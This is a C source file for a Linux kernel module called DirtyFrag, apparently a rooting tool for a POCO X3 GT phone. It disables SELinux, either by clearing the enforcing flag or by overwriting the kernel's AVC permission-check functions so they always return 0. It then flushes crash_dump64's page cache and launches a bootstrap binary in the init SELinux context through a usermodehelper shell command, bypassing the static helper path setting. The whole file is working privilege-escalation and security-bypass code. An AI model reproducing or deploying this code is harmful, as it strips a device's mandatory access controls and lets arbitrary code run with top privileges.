/*
 * dfroot.c — DirtyFrag kernel module for POCO X3 GT (4.14.186, mt6893).
 *
 * On 4.14, kallsyms_lookup_name is EXPORT_SYMBOL_GPL and directly callable.
 * Because the stock kernel has CONFIG_KALLSYMS_ALL=n, data symbols such as
 * selinux_state cannot be resolved by kallsyms; fall back to patching the AVC
 * text permission checks to return 0 before launching bootstrap via UMH.
 *
 * Kept strictly gnu89-compatible (all declarations at top of block) for Kbuild.
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <linux/dcache.h>
#include <linux/fs.h>
#include <linux/init.h>
#include <linux/kallsyms.h>
#include <linux/kernel.h>
#include <linux/kmod.h>
#include <linux/module.h>
#include <linux/namei.h>

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("DirtyFrag LKM — POCO X3 GT 4.14 mt6893");

/* Paths used to restore crash_dump64 and launch DirtyFrag's bootstrap binary. */
static const char SHELL_PATH[] = "/system/bin/sh";
static const char BOOTSTRAP_PATH[] =
    "/data/user_de/0/dev.shingwong08.dirtyfrag.chopin/bootstrap";
static const char CRASH_DUMP_PATH[] = "/apex/com.android.runtime/bin/crash_dump64";

/* Byte offset of selinux_state.enforcing on this MTK 4.14 kernel. */
#define SELINUX_ENFORCING_OFFSET 1
/* Size of the shell command buffer passed to call_usermodehelper_setup(). */
#define UMH_COMMAND_SIZE 512
/* Number of AArch64 instructions written by patchFunctionReturnZero(). */
#define RETURN_ZERO_INSN_COUNT 3
/* AArch64 encoding: BTI C ; MOV X0, #0 ; RET. */
#define INSN_BTI_C     0xd503245fu
#define INSN_MOV_X0_0  0xd2800000u
#define INSN_RET       0xd65f03c0u
#define ARM64_INSN_BYTES 4

typedef void *(*UmhSetupFn)(
    const char *path,
    char **arguments,
    char **environment,
    gfp_t gfpFlags,
    void *initCallback,
    void *cleanupCallback,
    void *contextData
);
typedef int (*UmhExecFn)(void *subprocessInfo, int waitMode);
typedef int (*KernPathFn)(const char *path, unsigned int flags, struct path *resultPath);
typedef int (*InvalidatePagesFn)(struct address_space *mapping);
typedef void (*PathPutFn)(const struct path *path);
typedef int (*InsnPatchTextFn)(void *addresses[], u32 instructions[], int instructionCount);

struct AvcPatchTarget {
    const char *symbolName;
    int isRequired;
};

static int disableSelinux(void);
static int patchFunctionReturnZero(
    InsnPatchTextFn insnPatchText,
    void *functionAddress
);
static void invalidateCrashDumpCache(void);
static int launchBootstrap(void);

/**
 * Module entry point: disable SELinux, restore crash_dump64 cache, launch bootstrap.
 * Returns -ENODEV so the module unloads immediately without keeping hooks active.
 *
 * Returns:
 *     int: -ENODEV on success, -EINVAL when a required kernel step fails.
 */
static __init int initDfrootModule(void)
{
    if (disableSelinux() != 0) {
        return -EINVAL;
    }

    invalidateCrashDumpCache();

    if (launchBootstrap() != 0) {
        return -EINVAL;
    }

    /* Return -ENODEV to unload immediately and avoid MediaTek mrdump callbacks. */
    return -ENODEV;
}

/**
 * Module exit callback (required by module_exit, unused due to -ENODEV return).
 */
static void __exit exitDfrootModule(void)
{
}

/**
 * Clear selinux_state.enforcing when visible, otherwise patch AVC checks to return 0.
 *
 * Returns:
 *     int: 0 when SELinux enforcement is disabled, -EINVAL on failure.
 */
static int disableSelinux(void)
{
    static const struct AvcPatchTarget AVC_TARGETS[] = {
        { "avc_has_perm", 1 },
        { "avc_has_perm_noaudit", 1 },
        { "avc_has_perm_flags", 0 },
        { "avc_has_extended_perms", 0 },
    };
    const size_t targetCount = sizeof(AVC_TARGETS) / sizeof(AVC_TARGETS[0]);
    char *selinuxState;
    InsnPatchTextFn insnPatchText;
    size_t targetIndex;
    void *functionAddress;
    int patchedRequiredCount;

    selinuxState = (char *)kallsyms_lookup_name("selinux_state");
    if (selinuxState != NULL) {
        WRITE_ONCE(*(selinuxState + SELINUX_ENFORCING_OFFSET), 0);
        pr_info("dirtyfrag: selinux_state enforcing cleared\n");
        if (!READ_ONCE(*(selinuxState + SELINUX_ENFORCING_OFFSET))) {
            return 0;
        }
    } else {
        pr_info("dirtyfrag: selinux_state not in kallsyms (KALLSYMS_ALL=n)\n");
    }

    insnPatchText = (InsnPatchTextFn)kallsyms_lookup_name("aarch64_insn_patch_text");
    if (insnPatchText == NULL) {
        pr_err("dirtyfrag: aarch64_insn_patch_text not found\n");
        return -EINVAL;
    }

    patchedRequiredCount = 0;
    for (targetIndex = 0; targetIndex < targetCount; targetIndex++) {
        functionAddress = (void *)kallsyms_lookup_name(AVC_TARGETS[targetIndex].symbolName);
        if (functionAddress == NULL) {
            continue;
        }
        if (patchFunctionReturnZero(insnPatchText, functionAddress) == 0) {
            pr_info("dirtyfrag: %s patched\n", AVC_TARGETS[targetIndex].symbolName);
            if (AVC_TARGETS[targetIndex].isRequired) {
                patchedRequiredCount++;
            }
        }
    }

    if (patchedRequiredCount == 0) {
        pr_err("dirtyfrag: failed to patch SELinux AVC checks\n");
        return -EINVAL;
    }

    return 0;
}

/**
 * Overwrite the first three instructions of a kernel function to return 0.
 *
 * Parameters:
 *     Mandatory:
 *         - insnPatchText (InsnPatchTextFn): aarch64_insn_patch_text() pointer.
 *         - functionAddress (void *): Kernel text address to patch.
 * Returns:
 *     int: 0 on success, kernel error code otherwise.
 */
static int patchFunctionReturnZero(
    InsnPatchTextFn insnPatchText,
    void *functionAddress
)
{
    void *patchAddresses[RETURN_ZERO_INSN_COUNT];
    u32 patchInstructions[RETURN_ZERO_INSN_COUNT];

    patchAddresses[0] = functionAddress;
    patchAddresses[1] = (u8 *)functionAddress + ARM64_INSN_BYTES;
    patchAddresses[2] = (u8 *)functionAddress + (2 * ARM64_INSN_BYTES);

    patchInstructions[0] = INSN_BTI_C;
    patchInstructions[1] = INSN_MOV_X0_0;
    patchInstructions[2] = INSN_RET;

    return insnPatchText(patchAddresses, patchInstructions, RETURN_ZERO_INSN_COUNT);
}

/**
 * Drop crash_dump64's page cache so the original binary is reloaded from disk.
 */
static void invalidateCrashDumpCache(void)
{
    KernPathFn kernPath;
    InvalidatePagesFn invalidatePages;
    PathPutFn pathPut;
    struct path crashDumpPath;

    kernPath = (KernPathFn)kallsyms_lookup_name("kern_path");
    invalidatePages = (InvalidatePagesFn)kallsyms_lookup_name("invalidate_inode_pages2");
    pathPut = (PathPutFn)kallsyms_lookup_name("path_put");

    if (kernPath == NULL || invalidatePages == NULL || pathPut == NULL) {
        pr_err("dirtyfrag: page cache drop symbols missing\n");
        return;
    }

    if (kernPath(CRASH_DUMP_PATH, LOOKUP_FOLLOW, &crashDumpPath) != 0) {
        pr_err("dirtyfrag: kern_path failed for crash_dump64\n");
        return;
    }

    invalidatePages(crashDumpPath.dentry->d_inode->i_mapping);
    pathPut(&crashDumpPath);
    pr_info("dirtyfrag: cleared crash_dump64 page cache\n");
}

/**
 * Launch DirtyFrag's bootstrap binary in u:r:init:s0 context via usermodehelper.
 *
 * Returns:
 *     int: 0 when usermodehelper_exec() is invoked, -EINVAL if setup fails.
 */
static int launchBootstrap(void)
{
    static char command[UMH_COMMAND_SIZE];
    static char *environment[] = { "PATH=/system/bin", NULL };
    static char *arguments[] = { (char *)SHELL_PATH, "-c", command, NULL };
    UmhSetupFn umhSetup;
    UmhExecFn umhExec;
    void *subprocessInfo;
    int execResult;

    snprintf(
        command,
        sizeof(command),
        "touch /dev/dfm0;"
        "echo -n 'u:r:init:s0' > /proc/self/attr/exec;"
        "exec %s",
        BOOTSTRAP_PATH
    );

    umhSetup = (UmhSetupFn)kallsyms_lookup_name("call_usermodehelper_setup");
    umhExec = (UmhExecFn)kallsyms_lookup_name("call_usermodehelper_exec");
    if (umhSetup == NULL || umhExec == NULL) {
        pr_err("dirtyfrag: usermodehelper symbols missing (setup=%px exec=%px)\n",
               umhSetup, umhExec);
        return -EINVAL;
    }

    subprocessInfo = umhSetup(SHELL_PATH, arguments, environment, GFP_KERNEL, NULL, NULL, NULL);
    if (subprocessInfo == NULL) {
        pr_err("dirtyfrag: usermodehelper_setup returned NULL\n");
        return -EINVAL;
    }

    /* Bypass CONFIG_STATIC_USERMODEHELPER_PATH="" overriding path to empty. */
    ((struct subprocess_info *)subprocessInfo)->path = SHELL_PATH;

    execResult = umhExec(subprocessInfo, UMH_WAIT_EXEC);
    pr_info("dirtyfrag: usermodehelper_exec returned %d\n", execResult);

    return 0;
}

module_init(initDfrootModule);
module_exit(exitDfrootModule);
